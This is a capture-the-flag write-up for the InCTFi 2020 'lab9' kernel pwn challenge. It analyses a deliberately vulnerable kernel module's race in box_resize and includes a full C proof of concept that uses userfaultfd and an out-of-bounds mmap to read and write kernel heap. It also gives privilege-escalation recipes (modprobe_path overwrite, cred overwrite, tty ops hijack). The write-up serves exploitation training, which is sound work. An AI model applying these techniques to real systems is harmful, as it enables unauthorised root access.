# lab9 Writeup — InCTFi 2020 / bi0sCTF 2020 (Kernel Pwn)

## Challenge Information
- **Competition:** InCTFi 2020 (a.k.a. bi0sCTF 2020)
- **Category:** pwn (kernel exploitation)
- **Challenge Name:** lab9
- **Author:** night_f0x (teambi0s)
- **Module:** `mod.ko` (description "kpwn", author teambi0s)
- **Kernel:** Linux 4.9.231 SMP
- **Description:** "All your secrets are safe in ring0"
- **Flag:** `***REDACTED***`

## Challenge Setup

The challenge boots a QEMU VM (`start.sh`):

```bash
qemu-system-x86_64 \
    -cpu qemu64 \
    -m 128 \
    -kernel bzImage \
    -nographic \
    -append "console=ttyS0 init=/init quiet" \
    -initrd rootfs.img \
    -monitor /dev/null
```

Inside the VM (`init` script):
- A custom kernel module `/mod.ko` is loaded via `insmod /mod.ko`
- Character device `/dev/mod` is created (`mknod /dev/mod c 100 0`) with `o+rw` (world read/write)
- `/flag` has permissions `700` (root-only read)
- `kptr_restrict=1` and `perf_event_paranoid=1` are set (standard kernel hardening)
- `busybox` has the suid bit set
- User logs in as `user` (uid 1000)

### Extracting the Module

The `rootfs.img` is a gzip-compressed cpio archive. Extract it:

```bash
# Decompress
cp rootfs.img rootfs.img.gz
gunzip rootfs.img.gz
# Extract cpio
mkdir rootfs && cd rootfs
cpio -idmv < ../rootfs.img
# Key files
#   init          - boot script
#   mod.ko        - vulnerable kernel module
#   flag          - the flag (root-only, 700)
```

Analyze `mod.ko` with tools like `readelf`, `objdump`, or `Ghidra`/IDA. The official source is available at the teambi0s GitHub repo (`InCTFi/2020/Pwn/lab9/src/mod.c`).

---

## Module Analysis

### Data Structure

The module manages an "encrypted box" stored in `file->private_data`:

```c
#define BOX_SIZE 0x1000

struct encBox {
    size_t boxSize;   // +0x00: size of data buffer (initially BOX_SIZE = 0x1000)
    size_t boxKey;    // +0x08: XOR encryption key (initially 0)
    char  *boxPtr;    // +0x10: pointer to data buffer (kzalloc'd 0x1000)
};
```

### File Operations

The module registers char device major 100, name `"mod"`, with these handlers:

| Operation | Function | Description |
|-----------|----------|-------------|
| `open` | `device_open` | Allocates `encBox` (0x18 bytes), sets `boxSize=0x1000`, `boxPtr=kzalloc(0x1000)`, `boxKey=0` |
| `mmap` | `device_mmap` | Maps `boxPtr` into userspace via `remap_pfn_range` (bounds-checked by `boxSize`) |
| `release` | `device_release` | No-op (returns 0) |
| `ioctl` | `device_ioctl` | Dispatches to lock/unlock/set/resize handlers |

### IOCTL Interface

| IOCTL | Command | Handler | Description |
|-------|---------|---------|-------------|
| `0x1337` | `IOCTL_LOCK_BOX` | `box_lock` | Validates key, XORs entire buffer with key |
| `0x1338` | `IOCTL_UNLOCK_BOX` | `box_unlock` | Same as lock (XOR is self-inverse) |
| `0x1339` | `IOCTL_SET_BOX` | `box_set` | Sets `boxKey` from user-supplied 8-byte value |
| `0x133a` | `IOCTL_RESIZE_BOX` | `box_resize` | Reads new size + key, validates, reallocates buffer |

### Key Functions (from source)

**`box_resize` (ioctl 0x133a) — THE VULNERABLE FUNCTION:**

```c
static int box_resize(struct encBox *box, char *attr) {
    size_t size = 0;
    ssize_t err = 0;
    char *ptr;
    if (copy_from_user(&size, (char *)attr, sizeof(size_t)))  // (1) read size from user
        return -EFAULT;
    box->boxSize = size;                                       // (2) SET boxSize BEFORE validation!
    err = box_validate(box, ((char *)attr + sizeof(size_t)));  // (3) copy_from_user for key → STALLABLE
    if(err) {
        box->boxSize = 0;
        return err;
    }
    ptr = (char *) kzalloc(size, GFP_KERNEL);                  // (4) reallocate buffer (only if validation passes)
    if (!ptr) {
        box->boxSize = 0;
        return -ENOMEM;
    }
    box->boxPtr = ptr;                                         // (5) update boxPtr to new buffer
    return 0;
}
```

**`box_validate`:**

```c
static int box_validate(struct encBox *box, char *attr) {
    size_t key = 0;
    if (box->boxKey == 0) return -EINVAL;
    if (copy_from_user(&key, (char *)attr, sizeof(size_t)))   // ← can be stalled with userfaultfd!
        return -EFAULT;
    if (box->boxKey != key) return -EINVAL;
    return 0;
}
```

**`device_mmap`:**

```c
static int device_mmap(struct file *file, struct vm_area_struct *vma) {
    size_t vma_size = vma->vm_end - vma->vm_start;
    size_t offset = vma->vm_pgoff << PAGE_SHIFT;
    ENC_BOX *box = (ENC_BOX *)file->private_data;
    // Bounds check uses box->boxSize:
    if (vma_size <= box->boxSize && offset <= box->boxSize &&
        vma_size + offset <= box->boxSize) {
        remap_pfn_range(vma, vma->vm_start, virt_to_pfn(box->boxPtr),
                        vma_size, vma->vm_page_prot);
    }
    return 0;
}
```

**`crypt_box` (called by lock/unlock):**

```c
static int crypt_box(struct encBox *box) {
    int i;
    for (i = 0; i < BOX_SIZE / sizeof(size_t); i += 1)    // ← hardcoded to 0x1000, NOT box->boxSize!
        ((size_t *)box->boxPtr)[i] ^= box->boxKey;
    return BOX_SIZE;
}
```

---

## Vulnerability Analysis

### Primary Bug: Race Condition in `box_resize` via `userfaultfd`

The critical vulnerability is a **TOCTOU (time-of-check/time-of-use) race** in `box_resize`:

1. **Step (2)** sets `box->boxSize = size` (user-controlled, e.g., `0x2000`) **immediately** after reading the size from userspace.
2. **Step (3)** calls `box_validate`, which does `copy_from_user` to read the key from userspace.
3. `copy_from_user` can be **stalled** using `userfaultfd` — if the key's memory page is registered with a userfaultfd, the kernel blocks until the userspace fault handler responds.
4. During this stall, `box->boxSize` is already set to `0x2000`, but `boxPtr` still points to the **original 0x1000-byte buffer**.
5. In the userfaultfd handler, the attacker calls `mmap()` on `/dev/mod` requesting `0x2000` bytes. The `device_mmap` bounds check passes because `box->boxSize == 0x2000`, and `remap_pfn_range` maps `0x2000` bytes starting from `boxPtr` — but `boxPtr` only has `0x1000` bytes allocated!
6. The result: **userspace gets read/write access to `0x1000` bytes of adjacent kernel heap memory** beyond the original buffer.

This is an **out-of-bounds mmap** that gives arbitrary kernel heap read/write.

### Secondary Bug: Hardcoded XOR Loop

`crypt_box` iterates `BOX_SIZE / sizeof(size_t)` = `0x200` times regardless of `box->boxSize`. If `box_resize` sets a smaller `boxSize` and reallocates a smaller buffer, calling `LOCK_BOX`/`UNLOCK_BOX` will XOR `0x1000` bytes starting from the (now smaller) buffer — a **heap buffer overflow**. However, the primary exploitation path uses the race condition above.

### Why `userfaultfd`?

On kernel 4.9, `userfaultfd` is available to unprivileged users (the `unprivileged_userfaultfd` sysctl defaults to 1). It lets userspace register a memory region so that any page fault on it triggers a handler thread, effectively pausing the kernel thread that faulted. This extends the race window from microseconds to **indefinitely**.

---

## Exploitation Strategy

### Overview

```
┌─────────────────────────────────────────────────────────┐
│  1. Open /dev/mod → encBox with 0x1000 buffer (boxPtr)   │
│  2. ioctl SET_BOX → set boxKey = 0xdeadbeef              │
│  3. mmap two adjacent pages; register userfaultfd on 2nd │
│  4. Place Resize struct spanning page boundary:          │
│       page1[... | size=0x2000] | page2[key=0xdeadbeef]    │
│  5. ioctl RESIZE_BOX(resize) → kernel:                   │
│       copy_from_user(size) → size=0x2000  [page1, OK]    │
│       box->boxSize = 0x2000                               │
│       box_validate → copy_from_user(key) → FAULT [page2] │
│  6. ★ userfaultfd handler fires ★                       │
│       → mmap(/dev/mod, 0x2000) → maps 0x2000 from boxPtr │
│       → now userspace has 0x2000 bytes of kernel heap!   │
│  7. Read adjacent heap to leak kernel pointers           │
│  8. Overwrite modprobe_path / cred / ops for privesc      │
│  9. Read /flag                                            │
└─────────────────────────────────────────────────────────┘
```

### Step-by-Step

#### Step 1: Open device and set key

```c
int fd = open("/dev/mod", O_RDWR);
// encBox created: boxSize=0x1000, boxKey=0, boxPtr=kzalloc(0x1000)

size_t key = 0xdeadbeef;
ioctl(fd, IOCTL_SET_BOX, &key);   // boxKey = 0xdeadbeef
```

#### Step 2: Set up userfaultfd trap

Map two adjacent anonymous pages. Register the **second** page with `userfaultfd`:

```c
void *base = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
void *page1 = base;              // first page (faults in normally)
void *page2 = base + 0x1000;     // second page (userfaultfd-monitored)

// Register userfaultfd on page2
int uffd = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
struct uffdio_api api = { .api = UFFD_API };
ioctl(uffd, UFFDIO_API, &api);
struct uffdio_register reg = {
    .range = { .start = (unsigned long)page2, .len = 0x1000 },
    .mode = UFFDIO_REGISTER_MODE_MISSING
};
ioctl(uffd, UFFDIO_REGISTER, &reg);

// Start fault handler thread
pthread_t thr;
pthread_create(&thr, NULL, fault_handler, (void*)(long)uffd);
```

#### Step 3: Place Resize struct at page boundary

```c
struct Resize { size_t size; size_t key; };

// Place at end of page1 so size is on page1, key is on page2
struct Resize *rz = (struct Resize *)(page1 + 0x1000 - sizeof(size_t));
rz->size = 0x2000;   // on page1, immediately readable
// rz->key will be on page2 → triggers userfaultfd when kernel reads it
```

#### Step 4: Trigger the race

```c
ioctl(fd, IOCTL_RESIZE_BOX, rz);
// Kernel flow in box_resize:
//   copy_from_user(&size, rz, 8)      → reads 0x2000 from page1 (OK)
//   box->boxSize = 0x2000             ← boxSize is now 0x2000!
//   box_validate(box, rz+8)           → copy_from_user(&key, rz+8, 8)
//                                      rz+8 is on page2 → PAGE FAULT
//   ★ KERNEL BLOCKS HERE ★
//   ★ userfaultfd handler runs ★
```

#### Step 5: In the userfaultfd handler — mmap the extended region

```c
void *fault_handler(void *arg) {
    long uffd = (long)arg;
    struct uffd_msg msg;
    // Wait for page fault event
    struct pollfd pfd = { .fd = uffd, .events = POLLIN };
    poll(&pfd, 1, -1);
    read(uffd, &msg, sizeof(msg));  // UFFD_EVENT_PAGEFAULT

    // ★ BOX->boxSize IS NOW 0x2000, boxPtr IS STILL THE OLD 0x1000 BUFFER ★
    // Call mmap to map 0x2000 bytes from boxPtr
    void *kmap = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    // device_mmap checks: 0x2000 <= boxSize(0x2000) ✓
    // remap_pfn_range maps 0x2000 bytes from boxPtr
    // → first 0x1000 = box buffer (known)
    // → next  0x1000 = ADJACENT KERNEL HEAP (read/write!)

    // Read kernel heap data (leak pointers, find objects)
    hexDump(kmap + 0x1000, 0x100);   // dump adjacent heap

    // Write to kernel heap (corrupt adjacent objects)
    // ((size_t*)(kmap + 0x1000))[0] = some_value;

    // Resolve the fault so box_validate can continue
    char *page = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE,
                      MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    size_t key_val = 0xdeadbeef;
    memcpy(page, &key_val, sizeof(key_val));   // provide the correct key
    struct uffdio_copy copy = {
        .dst = msg.arg.pagefault.address & ~0xFFF,
        .src = (unsigned long)page,
        .len = 0x1000, .mode = 0, .copy = 0
    };
    ioctl(uffd, UFFDIO_COPY, &copy);
    return NULL;
}
```

#### Step 6: Privilege Escalation

With read/write on adjacent kernel heap, escalate to root. Approaches for kernel 4.9.231:

**Option A — `modprobe_path` overwrite:**
1. Read adjacent heap to find a kernel pointer (e.g., a `struct file` or `task_struct` pointer) → leak KASLR base.
2. Calculate `modprobe_path` address = `kernel_base + offset`.
3. Overwrite `modprobe_path` to point to a user-controlled path (e.g., `/tmp/x`).
4. Create `/tmp/x` as a script: `#!/bin/sh\ncat /flag > /tmp/flag\nchmod 777 /tmp/flag`.
5. Trigger modprobe by executing a file with invalid magic bytes: `echo -ne '\xff\xff\xff\xff' > /tmp/dummy && chmod +x /tmp/dummy && /tmp/dummy`.
6. The kernel invokes `modprobe_path` script as root → reads `/flag` → writes to `/tmp/flag`.
7. Read `/tmp/flag`.

**Option B — `cred` structure overwrite:**
1. Leak `task_struct` address from adjacent heap or via `current` task.
2. Find `cred` pointer in `task_struct` (offset depends on kernel version).
3. Overwrite `uid`, `gid`, `euid`, `egid`, etc. to 0.
4. Now running as root → `cat /flag`.

**Option C — `tty_struct` ops hijack (if SMEP is off):**
1. Spray `tty_struct` objects into adjacent heap (open many `/dev/ptmx`).
2. Overwrite `tty_struct->ops` to point to a fake ops table in userspace.
3. Trigger a tty operation (e.g., `ioctl(tty_fd, ...)`).
4. Kernel calls fake function pointer → execute shellcode or ROP.

> **Note on protections:** With `-cpu qemu64`, SMEP/SMAP are typically **not** enabled (qemu64 CPU model lacks these features). KASLR may be on depending on kernel config. If KASLR is on, leak a kernel pointer from the heap first.

#### Step 7: Read the flag

```bash
cat /flag
# Output: ***REDACTED***
```

---

## PoC Exploit (Read/Write Primitive)

This is the official PoC from teambi0s demonstrating the heap read/write primitive:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <linux/userfaultfd.h>
#include <pthread.h>
#include <poll.h>
#include <errno.h>

#define IOCTL_LOCK_BOX    0x1337
#define IOCTL_UNLOCK_BOX  0x1338
#define IOCTL_SET_BOX     0x1339
#define IOCTL_RESIZE_BOX  0x133a

#define errExit(msg) do { perror(msg); exit(EXIT_FAILURE); } while (0)

int g_fd;

struct Resize { size_t size; size_t key; };

void hexDump(unsigned char *buf, int len) {
    for (int i = 0; i < len; i += 4) {
        if (i % 16 == 0) printf("\n%04x ", i);
        printf(" %02x%02x%02x%02x", buf[i], buf[i+1], buf[i+2], buf[i+3]);
    }
    printf("\n");
}

int trigger() {
    unsigned long size = 0x2000;
    void *addr = mmap((void*)0x52424000, size, PROT_READ|PROT_WRITE,
                      MAP_SHARED, g_fd, 0);
    if (addr == MAP_FAILED) { perror("mmap"); return -1; }
    printf("[+] Reading adjacent kernel heap:\n");
    hexDump(addr + 0x1000, 0x20);
    printf("[+] Writing to adjacent kernel heap:\n");
    ((size_t *)(addr + 0x1000))[0] = 0xdeadbeef;
    hexDump(addr + 0x1000, 0x20);
    return 1;
}

static void *fault_handler_thread(void *arg) {
    long uffd = (long)arg;
    static char *page = NULL;
    struct uffd_msg msg;
    struct uffdio_copy uffdio_copy;
    ssize_t nread;

    if (!page) {
        page = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE,
                    MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
        if (page == MAP_FAILED) errExit("mmap");
    }

    struct pollfd pollfd = { .fd = uffd, .events = POLLIN };
    int nready = poll(&pollfd, 1, -1);
    if (nready == -1) errExit("poll");

    nread = read(uffd, &msg, sizeof(msg));
    if (nread != sizeof(msg)) errExit("read");

    if (msg.event != UFFD_EVENT_PAGEFAULT) {
        fprintf(stderr, "Unexpected event\n");
        exit(EXIT_FAILURE);
    }
    printf("[*] Page fault at %llx\n", msg.arg.pagefault.address);

    // ★ RACE WINDOW: box->boxSize is already 0x2000, boxPtr is old 0x1000 buffer ★
    trigger();  // mmap 0x2000 from boxPtr → access adjacent kernel heap

    // Resolve the fault with the correct key
    size_t key = 0xdeadbeef;
    memcpy(page, &key, sizeof(key));
    uffdio_copy.src = (unsigned long)page;
    uffdio_copy.dst = (unsigned long)msg.arg.pagefault.address & ~0xFFF;
    uffdio_copy.len = 0x1000;
    uffdio_copy.mode = 0;
    uffdio_copy.copy = 0;
    if (ioctl(uffd, UFFDIO_COPY, &uffdio_copy) == -1)
        errExit("ioctl(UFFDIO_COPY)");
    return NULL;
}

int main() {
    g_fd = open("/dev/mod", O_RDWR);
    if (g_fd < 0) errExit("open");

    // Set the encryption key
    size_t key = 0xdeadbeef;
    ioctl(g_fd, IOCTL_SET_BOX, &key);

    // Map two pages; register userfaultfd on second
    void *base = mmap((void*)0xdead0000, 0x2000, PROT_READ|PROT_WRITE,
                      MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED) errExit("mmap");

    long uffd = syscall(__NR_userfaultfd, O_CLOEXEC|O_NONBLOCK);
    if (uffd == -1) errExit("userfaultfd");
    struct uffdio_api uffdio_api = { .api = UFFD_API };
    ioctl(uffd, UFFDIO_API, &uffdio_api);
    struct uffdio_register reg = {
        .range = { .start = (unsigned long)(base + 0x1000), .len = 0x1000 },
        .mode = UFFDIO_REGISTER_MODE_MISSING
    };
    ioctl(uffd, UFFDIO_REGISTER, &reg);

    pthread_t thr;
    pthread_create(&thr, NULL, fault_handler_thread, (void*)uffd);

    // Place Resize struct at page boundary:
    //   size (on page 1) → 0x2000
    //   key  (on page 2) → triggers userfaultfd
    struct Resize *rz = (struct Resize *)(base + 0x1000 - sizeof(size_t));
    rz->size = 0x2000;

    // Trigger the race
    ioctl(g_fd, IOCTL_RESIZE_BOX, rz);

    pthread_join(thr, NULL);
    return 0;
}
```

### Compiling and Running

On the target VM (or cross-compile and transfer):

```bash
# If gcc is available on the VM:
gcc -o exploit exploit.c -static -lpthread

# Transfer to VM (e.g., base64 encode/decode or wget)
# Run:
./exploit
```

If the VM lacks a compiler, build a static binary externally and pack it into a new rootfs, or use `busybox` utilities + inline shell.

---

## Full Exploitation Flow Summary

```
1. Extract mod.ko from rootfs.img (gzip + cpio)
2. Reverse engineer mod.ko → identify encBox structure, 4 ioctls, mmap handler
3. Identify vulnerability: box_resize sets boxSize before copy_from_user for key
4. Use userfaultfd to stall copy_from_user during box_validate
5. During stall: mmap(/dev/mod, 0x2000) → maps 0x2000 from old 0x1000 buffer
6. Now have read/write on 0x1000 bytes of adjacent kernel heap
7. Leak kernel pointers from adjacent heap (defeat KASLR if needed)
8. Overwrite modprobe_path (or cred/ops) for privilege escalation
9. Trigger modprobe (or creds change) → gain root
10. cat /flag → ***REDACTED***
```

---

## References

- **Official source & PoC:** https://github.com/teambi0s/InCTFi/tree/master/2020/Pwn/lab9
- **Predecessor challenge writeup (pwnbox InCTFi 2019):** https://vishnudevtj.github.io/notes/pwnbox-incti-2019
- **mmap exploitation whitepaper (F-Secure/MWR):** https://labs.f-secure.com/assets/BlogFiles/mwri-mmap-exploitation-whitepaper-2017-09-18.pdf
- **userfaultfd man page:** https://man7.org/linux/man-pages/man2/userfaultfd.2.html
- **Linux 4.9.231 source:** https://elixir.bootlin.com/linux/v4.9.231/source

## Key Techniques

| Technique | Purpose |
|-----------|---------|
| `userfaultfd` | Stall `copy_from_user` to extend the race window indefinitely |
| Page boundary struct placement | Ensure `size` is readable but `key` triggers a page fault |
| `remap_pfn_range` OOB | Map more kernel heap than the actual buffer size |
| Kernel heap read/write | Leak addresses and corrupt adjacent kernel objects |
| `modprobe_path` overwrite | Privilege escalation to root (run script as root) |
| `kcmp` syscall | Verify object identity for heap spray (optional) |